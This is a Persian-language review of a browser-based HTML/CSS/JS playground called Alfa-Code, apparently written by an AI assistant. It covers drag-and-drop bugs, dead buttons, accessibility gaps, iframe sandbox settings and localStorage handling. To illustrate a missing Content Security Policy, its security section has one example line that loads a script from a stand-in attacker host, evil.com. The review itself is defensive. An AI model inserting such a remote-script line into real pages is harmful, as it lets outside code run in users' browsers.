ارزیابی کامل فایل Alfa-Code

🔴 باگ‌های عملکردی مهم

1. Drag & Drop فقط روی textarea اول کار می‌کند

فقط taHtml هندلر drop دارد. اگر کاربر فایلی را روی textarea مربوط به CSS/JS یا هر جای دیگر صفحه رها کند، مرورگر به سمت فایل ناوبری می‌کند و کار کاربر از دست می‌رود. باید یک dragover/drop سراسری روی document یا کل .split وجود داشته باشد که preventDefault() بزند.

```js
// این‌ها فقط روی taHtml هستند:
taHtml.addEventListener("drop", ...);
// CSS/JS/کل صفحه هیچ protection ندارند
```

2. تمام دکمه‌های Header و Preview هیچ handler ندارند

Undo, Redo, Download, Clear, Reset, Search, Settings, Help, Refresh, Run, Copy, Share, Fullscreen — همه فقط ظاهری هستند و کلیک روی آن‌ها هیچ کاری نمی‌کند. این بزرگ‌ترین مشکل UX است. کاربر فکر می‌کند دکمه‌ای کار می‌کند و می‌بیند نمی‌کند.

به‌طور خاص:

· Download: کاربر انتظار دارد کد خود را ذخیره کند — هیچ راهی برای export وجود ندارد
· Reset: راهی برای پاک کردن localStorage نیست، اگر کاربر خرابکاری کند نمی‌تواند برگردد
· Clear: نمی‌تواند همه‌چیز را پاک کند

3. aria-hidden روی sidebarها همیشه "false" است

```html
<aside class="sidebar sidebar--left" ... aria-hidden="false">
```

هنگامی که sidebar جمع می‌شود (is-open برداشته می‌شود)، aria-hidden هنوز "false" است. Screen readerها همچنان محتوای sidebar را می‌خوانند در حالی که فقط یک rail 56px می‌بینید. باید در applyOpen() این مقدار هم به‌روزرسانی شود.

4. HTML پس از import شامل <DOCTYPE>، <html>، <head>، <body> می‌شود

splitHTML فقط <style> و <script> را حذف می‌کند و بقیه را عیناً برمی‌گرداند. بنابراین کاربر در textarea با چیزی شبیه این روبرو می‌شود:

```html
<!DOCTYPE html>
<html>
<head><title>...</title></head>
<body><div>...</div></body>
</html>
```

این برای یک ویرایشگر کد خیلی گیج‌کننده است. باید doc.body.innerHTML استخراج شود، نه کل سند.

5. استخراج اسکریپت‌ها بدون بررسی type انجام می‌شود

```js
if (!s.src && s.textContent && s.textContent.trim()) scripts.push(s.textContent);
```

اگر کاربر <script type="application/json"> یا <script type="text/template"> داشته باشد، محتوای آن‌ها به‌عنوان JS واقعی به تب JS منتقل می‌شود و در buildDocument به‌صورت script اجرا می‌شود. این خطای ساختاری جدی است. باید فیلتر شود:

```js
var type = (s.getAttribute('type') || '').trim().toLowerCase();
if (type && type !== 'text/javascript' && type !== 'module' && type !== 'application/javascript') continue;
```

6. ناهماهنگی DOMParser با Regex در splitHTML

CSS/JS با DOMParser استخراج می‌شوند اما حذف از HTML با Regex انجام می‌شود. اگر DOMParser ساختار را نرمال‌سازی کند یا Escape های خاصی داشته باشد، ممکن است در بعضی اسناد، محتوا دوبار یا ناقص پردازش شود.

7. Escape کردن </style> و </script> بی‌اثر یا مشکل‌ساز

```js
var safeCss = css.replace(/<\/style/gi, '<\\/style');
var safeJs  = js.replace(/<\/script/gi, '<\\/script');
```

· در JS: <\/script> در string literal معتبر است، ولی اگر کاربر داخل یک comment مثل // </script> foo بنویسد، تبدیل به <\/script> می‌شود که هنوز comment است — مشکلی نیست. ولی اگر کاربر </script را داخل یک regex literal نوشته باشد (/<\/script/)، regex initial match نمی‌کند (چون \/ هست)، پس خوب کار می‌کند. اما در template literals مثل  `</script>` ، تبدیل به <\/script> می‌شود که در template literal معتبر است. در کل نسبتاً امن است ولی ۱۰۰٪ پوشش نمی‌دهد.
· در CSS: <\/style> معتبر است (escape برای /)، ولی اگر کاربر محتوای CSS را تغییر داده و در آینده چیزی اضافه کند، <\/style باقی می‌ماند و خوانایی را کم می‌کند.

8. srcdoc بدون <base> — URLهای نسبی می‌شکنند

اگر کاربر <img src="logo.png"> بنویسد، URL نسبت به URL صفحه والد (که کاربر در مرورگر باز کرده) resolve می‌شود، نه نسبت به پروژه کاربر. باید یک <base href="..."> یا توجه به این موضوع وجود داشته باشد.

---

🟠 نواقص UX

9. Toast ۲.۶ ثانیه‌ای برای پیام‌های طولانی کافی نیست

پیام import: "Imported filename.html — CSS: 1523 chars · JS: 890 chars · HTML: 2340 chars" — این پیام در ۲.۶ ثانیه ناپدید می‌شود و کاربر فرصت خواندنش را ندارد. باید مدت زمان بر اساس طول پیام تنظیم شود:

```js
var duration = Math.max(2600, msg.length * 60);
```

10. Resizer موقعیت اشتباه در حالت بسته

```css
.sidebar-resizer--left { left: calc(var(--left-w) - 5px); }
```

--left-w همیشه 240px است، حتی اگر کاربر عرض را تغییر داده باشد یا sidebar بسته باشد. در حالت بسته (sidebar فقط 56px است)، resizer در 235px قرار دارد ولی pointer-events: none دارد — پس کار می‌کند ولی «منطقه مرده» بین rail و resizer وجود دارد که کاربر فکر می‌کند می‌تواند drag کند ولی نمی‌تواند.

11. هیچ console/error نمایشی برای JS کاربر وجود ندارد

اگر کد JS کاربر خطای syntax یا runtime داشته باشد، هیچ بازخوردی نمی‌بیند. باید به devtools مراجعه کند. یک پنل «Console» زیر preview می‌توانست این را حل کند. راه دیگر: گوش دادن به window.onerror در iframe از طریق postMessage.

12. Hover-expand sidebar آزاردهنده است

با pointerenter روی کل .sidebar، hover باز می‌کند و با ۲۵۰ms تاخیر می‌بندد. اگر کاربر در حال حرکت ماوس به سمت یک آیتم nav باشد و از rail عبور کند، ناخواسته باز/بسته می‌شود. همچنین کاربر نمی‌تواند به راحتی rail را ببیند بدون اینکه sidebar باز شود.

13. Tab فعال persist نمی‌شود

اگر کاربر روی CSS کار می‌کند و صفحه را refresh کند، تب HTML فعال می‌شود.

14. دکمه‌های Refresh/Run در Preview اضافی هستند

چون render خودکار با تاخیر ۲۵۰ms انجام می‌شود، دکمه «Refresh» یا «Run» کاربرد اضافی دارد ولی کاربر انتظار رفتار خاص دارد و می‌بیند هیچ اتفاقی نمی‌افتد.

15. Undo/Redo با دکمه کار نمی‌کند، فقط Ctrl+Z

باید به document.execCommand('undo') وصل شود یا state history دستی مدیریت شود.

16. دکمه Clear تأیید نمی‌خواهد

اگر کار کند، کاربر باید یک confirm ببیند یا Undo داشته باشد.

---

🟡 مشکلات دسترس‌پذیری (Accessibility)

17. Resizer با tabindex="0" ولی نامرئی

وقتی is-active نیست، opacity: 0; pointer-events: none است. کاربر کیبورد می‌تواند Tab کند به آن (چون tabindex=0)، ولی چیزی نمی‌بیند. opacity: 0 باید focus-visible را override کند یا tabindex در حالت غیرفعال -1 شود.

18. aria-controls روی sidebar toggle به id اشاره می‌کند

این خوب است، ولی aria-expanded روی toggle به درستی toggle می‌شود، ولی aria-hidden روی sidebar اینطور نیست (بند 3).

19. Tab keyboard navigation ناقص

فقط ArrowLeft/ArrowRight. باید Home/End هم پشتیبانی شوند. همچنین aria-controls روی tabها درست ست شده ولی tab panel باید هنگام مخفی بودن hidden داشته باشد (به جای display: none صرف).

20. role="separator" بدون aria-valuetext

aria-valuemin/max/now ست شده‌اند، ولی aria-valuetext (مثلاً «240 pixels») بهتر است.

21. <label> به عنوان دکمه

<label for="importFile" role="button" tabindex="0"> — این ترکیب unconventional است. یک <button type="button"> که click آن importFile.click() را صدا بزند خیلی تمیزتر و قابل‌اعتمادتر است.

---

🔵 مسائل امنیتی

22. Sandbox اگرچه محدود است ولی allow-scripts دارد

allow-scripts + allow-popups = کاربر می‌تواند کد دلخواه اجرا کند و popup باز کند. allow-same-origin ندارد، پس به localStorage/والد دسترسی ندارد — این خوب است. اما allow-popups می‌تواند برای phishing استفاده شود. اگر app برای کاربر خودتان است، OK است، ولی اگر عمومی است، allow-popups را حذف کنید.

23. srcdoc و نبود CSP

اگر کد کاربر <script src="http://evil.com/x.js"> بنویسد، از سرور خارجی اجرا می‌شود (چون sandbox فقط محدودیت‌های بر روی origin خودش را دارد). اگر مدل threat شما شامل import کد از کاربران دیگر است، باید CSP در نظر بگیرید.

24. localStorage بدون quota error handling

اگر localStorage پر شود، save بی‌صدا شکست می‌خورد (try/catch خالی). کاربر فکر می‌کند کارش ذخیره شده اما ذخیره نشده. باید toast نمایش دهد.

---

🟢 باگ‌های جزئی و موارد کمرنگ

25. Alfa-Code — typo احتمالی

آیا منظور Alpha-Code است؟ (آلفا به انگلیسی با ph نوشته می‌شود). اگر عمدی است، نادیده بگیرید، ولی معمولاً این نوع برندسازی «Alpha» است.

26. safeCss.replace ممکن است بهینه نباشد

با اینکه برای escape کار می‌کند، اگر CSS حاوی </style> در string باشد، جایگزین می‌شود. در CSS، content: "</style>" با <\/style جایگزین می‌شود که در CSS معتبر است ولی ظاهر را تغییر می‌دهد. اگر کاربر قبلاً <\/style نوشته باشد، تغییری نمی‌کند.

27. window.resize بستن sidebar زیر ۹۰۰px

if (window.innerWidth < 900) سایدبار را می‌بندد ولی در 768px به بعد دوباره mobile overlay می‌شود. بین 768-900 کاربر هیچ راهی ندارد سایدبار را باز نگه دارد — حتی با toggle که pinned می‌کند. منطق باید بازبینی شود.

28. beforeunload flushPersist فقط اگر event fire شود

در Safari و برخی موارد beforeunload بی‌صدا نادیده گرفته می‌شود. بهتر است visibilitychange + pagehide هم اضافه شود.

29. pointerenter/pointerleave روی resizer برای cancelClose

```js
resizer.addEventListener("pointerenter", cancelClose);
```

اگر sidebar بسته باشد، resizer pointer-events: none است، پس این listener هیچ‌وقت fire نمی‌شود. OK است ولی نامشخص.

30. looksLikeFullDocument خیلی ساده‌گیر است

فقط <!doctype html یا <html را چک می‌کند. اگر کاربر یک اسنیپت HTML با <style> بپیستد ولی بدون <html> wrapper، auto-split نمی‌شود. این طراحی است ولی بهتر است هنگام paste پیام بدهد: «این متن به نظر یک سند کامل نیست — از Import برای تقسیم خودکار استفاده کنید».

31. splitHTML محتوای <style> خالی را حذف می‌کند

درست است ولی اگر user یک فایل import کند که <style> خالی دارد، در خروجی CSS یک \n\n اضافه ایجاد می‌شود (با join کردن به صورت '\n\n').

32. Demo script alert() در sandbox

allow-modals دارد، پس کار می‌کند. اما اگر allow-modals در آینده حذف شود، demo خراب می‌شود. بهتر است از console.log یا یک رویداد postMessage استفاده شود.

33. tab active class تغییر می‌کند ولی tabindex

در activateTab، tabIndex درست تنظیم می‌شود (0 برای active، -1 برای غیرفعال). ✓ خوب است.

34. main min-height: 100vh با overflow: hidden روی body

```css
body { overflow: hidden; }
.main { min-height: 100vh; padding-top: 60px; padding-bottom: 56px; }
```

min-height: 100vh + padding = 100vh + 116px در محتوای main. اما main padding-box است. min-height: 100vh شامل padding است (چون box-sizing: border-box روی * اعمال شده). پس main می‌شود 100vh و محتوای داخلی آن 100vh - 116px می‌شود. .split هم 100vh - 116px دارد. ✓ سازگار.

35. .split-divider روی کیبورد

tabindex=0 دارد ولی بدون aria-label یا role کافی. role="separator" دارد با aria-orientation="vertical" — خوب. ولی کاربر نمی‌داند این handle چیست.

36. Toast container در سمت راست پایین

اگر کاربر با موبایل کار کند، toastها روی دکمه‌های پایین می‌افتند. باید زیر header قرار بگیرند یا در مرکز صفحه.

37. Undo/Redo روی textarea با Ctrl+Z کار می‌کند

این خوب است ولی کاربر انتظار دارد دکمه‌ها هم کار کنند.

38. save("alfa-code:html", taHtml.value) — ذخیره به‌صورت JSON string

```js
save("alfa-code:html", taHtml.value);
// در save: JSON.stringify(val)
```

یعنی localStorage شامل "\"<div>...</div>\"" می‌شود. راه بهتر: localStorage.setItem(key, val) مستقیم بدون JSON. حداقل برای رشته‌ها. الان کار می‌کند، ولی باعث escape شدن quote ها می‌شود که حجم localStorage را زیاد می‌کند.

39. saveTimer ۴۰۰ms debounce

برای متون طولانی (مثلاً import یک فایل ۵۰۰۰ کاراکتری)، ۴۰۰ms ممکن است به اندازه کافی نباشد که کاربر تایپ را متوقف کرده باشد. اگر کاربر سریع تایپ کند، save تا ۴۰۰ms بعد از توقف اتفاق می‌افتد. این رفتار مطلوب است.

40. pointerenter روی sidebar با e.pointerType !== "mouse"

روی trackpadهای برخی لپ‌تاپ‌ها (که به‌عنوان mouse report می‌شوند)، hover ناخواسته فعال می‌شود. قابل قبول.

---

📝 پیشنهادهای بهبود (خارج از باگ)

1. افزودن پنل Console برای نمایش خطاهای JS کاربر با postMessage از iframe
2. افزودن Download واقعی با Blob + URL.createObjectURL برای خروجی HTML کامل
3. افزودن دکمه Reset با تأیید برای بازگشت به حالت اولیه
4. افزودن syntax highlighting با کتابخانه‌هایی مثل CodeMirror یا Prism (چون textarea خالی خیلی خام است)
5. ذخیره تب فعال در localStorage
6. افزودن دکمه Export برای دانلود یک فایل HTML کامل شامل همه چیز
7. افزودن <base href> در srcdoc برای مسیرهای نسبی
8. رفع drag & drop سراسری با document.addEventListener('drop', e => e.preventDefault())
9. فیلتر کردن <script type="..."> غیر JS در splitHTML
10. تغییر aria-hidden داینامیک روی sidebar
11. اصلاح HTML output برای اینکه فقط body.innerHTML را در textarea بگذارد، نه کل سند
12. بازبینی hover behavior — شاید بهتر باشد sidebar به‌طور پیش‌فرض باز باشد و با کلیک بسته شود، یا hover با تأخیر طولانی‌تر (مثلاً ۵۰۰ms)

---

خلاصه اولویت‌ها

اولویت مورد
🔴 بحرانی Drag & drop در CSS/JS/صفحه → ناوبری مرورگر
🔴 بحرانی دکمه‌های بی‌کار (به‌خصوص Download و Reset)
🔴 بحرانی script type غیر JS به‌اشتباه استخراج می‌شود
🟠 مهم HTML خروجی از import شامل <!DOCTYPE>/<html>/<body>
🟠 مهم aria-hidden روی sidebar همیشه false
🟠 مهم Toast زمان کافی برای پیام‌های طولانی ندارد
🟠 مهم نبود Console output برای JS کاربر
🟡 متوسط Resizer موقعیت اشتباه در حالت بسته
🟡 متوسط Tab فعال persist نمی‌شود
🟢 جزئی Typo «Alfa» به‌جای «Alpha»
🟢 جزئی localStorage JSON stringify برای رشته‌ها

اگر بخواهید، می‌توانم پچ اصلاحی برای هر یک از این موارد بنویسم — به‌خصوص برای بندهای ۱، ۲، ۴ و ۵ که سریع‌ترین impact را دارند.
